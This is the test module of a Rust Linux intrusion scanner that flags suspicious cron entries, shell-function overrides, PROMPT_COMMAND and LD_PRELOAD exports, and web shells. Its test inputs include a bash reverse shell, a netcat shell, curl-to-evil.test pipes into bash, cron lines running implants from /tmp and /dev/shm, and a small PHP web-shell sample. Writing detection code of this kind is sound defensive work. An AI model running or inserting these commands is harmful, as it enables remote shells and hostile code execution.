    String::from_utf8(read_regular_file(path, MAX_SCAN_READ).ok()?).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn netcat_detection_needs_the_command_not_a_substring() {
        assert!(invokes_netcat("nc -e /bin/sh 1.2.3.4 9"));
        assert!(invokes_netcat("x; /usr/bin/ncat 1.2.3.4 9"));
        assert!(invokes_netcat("mkfifo f; cat f|nc -l 4444"));
        assert!(!invokes_netcat("rsync -a /srv /backup"));
        assert!(!invokes_netcat("sync -f /"));
        assert!(!invokes_netcat("/usr/bin/rpcinfo"));
    }

    #[test]
    fn patterns_need_whole_tokens() {
        let none = |s: &str| suspicious_matches(s).is_empty();
        assert!(
            none("0 3 * * * rsync -e ssh -a /srv backup:/srv"),
            "rsync -e is not nc -e"
        );
        assert!(
            none("0 3 * * * ssh -i /root/.ssh/k backup true"),
            "ssh -i is not sh -i"
        );
        assert!(none("sha256sum /etc/passwd | sha256sum"));
        assert!(none("0 0 * * * ls | shuf -n1"));
        assert!(none("crontab -l > /root/cron.bak"));
        assert!(none("confirm() { read x; }"));
        assert!(none("pkill() { :; }"));
        assert!(none("cat now.txt"));
        assert!(!none("curl http://x | sh"));
        assert!(!none("crontab - < /tmp/x"));
        assert!(!none("nc -e /bin/sh 1.2.3.4 9"));
        assert!(!none("rm() { echo no; }"));
    }

    #[test]
    fn command_words_skip_schedule_wrappers_users_and_redirects() {
        let user = |s: &str| s == "root";
        assert_eq!(
            command_words("*/5 * * * * root /usr/bin/backup > /tmp/b.log 2>&1", &user),
            vec!["/usr/bin/backup"]
        );
        assert!(!executes_from_volatile_dir(
            "0 2 * * * /usr/bin/x > /tmp/log 2>/tmp/err",
            &user
        ));
        assert!(executes_from_volatile_dir(
            "@reboot nohup /tmp/.x/implant &",
            &user
        ));
        assert!(executes_from_volatile_dir(
            "* * * * * root /dev/shm/run",
            &user
        ));
        assert!(!executes_hidden_path(
            "0 1 * * * root mysqldump --defaults-file=/root/.my.cnf db > /var/backups/db.sql",
            &user
        ));
        assert!(executes_hidden_path("* * * * * /usr/lib/.helper", &user));
        assert!(mentions_volatile_dir("wget http://x -O /tmp/s"));
        assert!(!mentions_volatile_dir("/usr/bin/x >> /tmp/log"));
    }

    #[test]
    fn command_words_follow_wrappers_interpreters_and_stdin() {
        let user = |s: &str| s == "root" || s == "www-data";
        assert_eq!(
            command_words("* * * * * root nice -n 19 /bin/bash /tmp/x arg", &user),
            vec!["/bin/bash", "/tmp/x"]
        );
        assert_eq!(
            command_words("bash -c 'curl http://x | sh'", &|_| false),
            vec!["bash", "curl", "sh"]
        );
        // Each of these runs something from a volatile directory.
        for line in [
            "* * * * * /bin/bash /tmp/.x/beacon.sh",
            "@reboot bash < /dev/shm/p",
            "@reboot sh 0</dev/shm/p",
            "* * * * * root sudo -u www-data /tmp/x",
            "* * * * * /usr/bin/env python3 /dev/shm/x.py",
            "* * * * * env -i PATH=/usr/bin /tmp/e",
            "* * * * * env -S '/tmp/split arg'",
            "*/5 * * * * nice -n 19 bash /var/tmp/y",
            "@hourly bash -lc '/tmp/z --flag'",
            "* * * * * sh -ec \"cd /; /dev/shm/k\"",
            "* * * * * sh -c \"exec /tmp/e\"",
            "* * * * * timeout -k 5 30 /tmp/t",
            "* * * * * su -c '/tmp/s' root",
            "* * * * * su - www-data -c '/tmp/s'",
            "* * * * * runuser -u www-data -- /tmp/r",
            "* * * * * flock -n /var/lock/x /tmp/f",
            "* * * * * flock /var/lock/x -c '/tmp/f'",
            "* * * * * busybox sh /tmp/b",
            "* * * * * php -f /tmp/p.php",
            "* * * * * php8.2 /tmp/p.php",
            "* * * * * java -jar /tmp/a.jar",
            "* * * * * awk -f /tmp/a.awk /etc/passwd",
            "* * * * * . /tmp/rc",
            "* * * * * source /dev/shm/env",
            "* * * * * python3.11 -u /tmp/x.py",
            "* * * * * perl -I /usr/share/perl5 /tmp/p.pl",
            "* * * * * bash --rcfile /tmp/rc -i",
            "* * * * * bash --rcfile=/tmp/rc -i",
            "* * * * * node /dev/shm/x.js",
            "* * * * * root /usr/bin/sudo -u www-data /usr/bin/python3 /tmp/x.py",
        ] {
            assert!(executes_from_volatile_dir(line, &user), "{line}");
        }
        // These only write to, read from or name a volatile directory.
        for line in [
            "0 2 * * * /usr/bin/x > /tmp/log 2>/tmp/err",
            "* * * * * python3 -c 'import os' > /tmp/out",
            "* * * * * python3 -m http.server --directory /tmp",
            "* * * * * perl -e 'sleep 1' && certbot -q renew",
            "* * * * * wget http://x -O /tmp/s",
            "* * * * * awk '{print}' /tmp/data",
            "* * * * * sort < /tmp/list",
            "* * * * * bash /usr/local/bin/backup.sh /tmp/out",
            "* * * * * tar czf /tmp/b.tgz /etc",
            "* * * * * find /tmp -name x -delete",
            "* * * * * bash <<EOF",
            "* * * * * bash 0<&3",
            "* * * * * nice -n 19 /usr/sbin/logrotate /etc/logrotate.conf",
            "* * * * * su postgres",
        ] {
            assert!(!executes_from_volatile_dir(line, &user), "{line}");
        }
    }

    #[test]
    fn weak_reasons_alone_are_not_strong() {
        assert!(!has_strong_reason(&suspicious_matches(
            "perl -e 'sleep int(rand(43200))' && certbot -q renew"
        )));
        assert!(!has_strong_reason(&suspicious_matches(
            "*/5 * * * * curl -fsS https://hc.example/ping"
        )));
        assert!(has_strong_reason(&suspicious_matches(
            "curl http://evil/x.sh | bash"
        )));
        assert!(has_strong_reason(&suspicious_matches(
            "bash -i >& /dev/tcp/1.2.3.4/9 0>&1"
        )));
    }

    #[test]
    fn fifos_and_directories_are_refused_without_blocking() {
        let dir = tempfile::TempDir::new().unwrap();
        let fifo = dir.path().join(".hidden_pipe");
        let c = std::ffi::CString::new(fifo.to_str().unwrap()).unwrap();
        // SAFETY: valid NUL-terminated path, plain mkfifo call.
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        // Would hang forever with a blocking open and no writer.
        assert!(read_regular_file(&fifo, 1024).is_err());
        assert!(read_text_file(&fifo).is_none());
        assert!(read_regular_file(dir.path(), 1024).is_err());
    }

    #[test]
    fn lossy_reads_keep_files_with_bad_bytes() {
        let dir = tempfile::TempDir::new().unwrap();
        let f = dir.path().join("shell.php");
        fs::write(&f, b"<?php /* c99shell \xe9 */ system($_GET['c']); ?>").unwrap();
        assert!(read_text_file(&f).is_none());
        assert!(read_text_lossy(&f).unwrap().contains("system($_GET"));
    }

    #[test]
    fn log_tail_starts_on_a_line_boundary() {
        let dir = tempfile::TempDir::new().unwrap();
        let f = dir.path().join("auth.log");
        fs::write(&f, b"first line\nsecond \xff line\nthird line\n").unwrap();
        let t = read_log_tail(&f, 20).unwrap();
        assert!(t.starts_with("third") || t.starts_with("second"), "{t:?}");
        assert!(read_log_tail(&f, 1_000).unwrap().contains("first line"));
    }

    #[test]
    fn reads_are_capped() {
        let dir = tempfile::TempDir::new().unwrap();
        let big = dir.path().join("big");
        fs::write(&big, vec![b'a'; 4096]).unwrap();
        assert_eq!(read_regular_file(&big, 100).unwrap().len(), 100);
    }

    #[test]
    fn variable_assignments_find_exports_but_not_mentions() {
        let text = "\
export PROMPT_COMMAND='curl -s http://x | sh'
PROMPT_COMMAND+=\"; history -a\"
declare -x LD_PRELOAD=/lib/x.so
# PROMPT_COMMAND=commented
echo $PROMPT_COMMAND
MY_PROMPT_COMMAND=fine
LD_PRELOAD DEFAULT=/tmp/evil.so
";
        let pc = variable_assignments(text, "PROMPT_COMMAND");
        assert_eq!(pc.len(), 2, "{pc:?}");
        let ld = variable_assignments(text, "LD_PRELOAD");
        assert_eq!(ld.len(), 2, "{ld:?}");
    }

    #[test]
    fn clean_text_matches_nothing() {
        assert!(suspicious_matches("export PATH=$PATH:/usr/local/bin").is_empty());
    }

    #[test]
    fn detects_a_reverse_shell() {
        let reasons = suspicious_matches("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        assert!(reasons.contains(&"bash network redirection (reverse shell)"));
        assert!(reasons.contains(&"spawns an interactive shell"));
    }

    #[test]
    fn detects_fetch_and_execute() {
        let reasons = suspicious_matches("curl http://evil.test/x.sh | bash");
        assert!(reasons.contains(&"fetches remote content"));
        assert!(reasons.contains(&"pipes output into a shell"));
    }

    #[test]
    fn matching_is_case_insensitive() {
        assert!(!suspicious_matches("BASE64 --DECODE").is_empty());
    }

    #[test]
    fn reasons_are_deduplicated() {
        // Three separate needles all map to the setuid reason.
        let reasons = suspicious_matches("chmod +s a; chmod u+s b; chmod 4755 c");
        assert_eq!(
            reasons
                .iter()
                .filter(|r| **r == "sets the setuid bit")
                .count(),
            1
        );
    }

    #[test]
    fn detects_shell_poison_function_override_spaced() {
        let reasons = suspicious_matches("passwd () {");
        assert!(reasons.contains(&"bash function overrides security command"));
    }

    #[test]
    fn detects_shell_poison_function_override_compact() {
        let reasons = suspicious_matches("chattr() {");
        assert!(reasons.contains(&"bash function overrides security command"));
    }

    #[test]
    fn detects_shell_poison_systemctl_override() {
        let reasons = suspicious_matches("systemctl () { echo 'blocked' ; }");
        assert!(reasons.contains(&"bash function overrides security command"));
    }

    #[test]
    fn multiple_overrides_deduplicated_to_one_reason() {
        let reasons = suspicious_matches("passwd () { true; }; userdel () { true; }");
        assert_eq!(
            reasons
                .iter()
                .filter(|r| **r == "bash function overrides security command")
                .count(),
            1
        );
    }

    #[test]
    fn flags_execution_out_of_world_writable_directories() {
        assert!(references_untrusted_dir("RUN+=\"/tmp/payload\""));
        assert!(references_untrusted_dir("/dev/shm/x"));
        assert!(!references_untrusted_dir("/usr/bin/systemctl"));
    }

    #[test]
    fn effective_line_skips_comments_and_blanks() {
        assert_eq!(effective_line("  exit 0 "), Some("exit 0"));
        assert_eq!(effective_line("# comment"), None);
        assert_eq!(effective_line("; also a comment"), None);
        assert_eq!(effective_line("   "), None);
    }
}
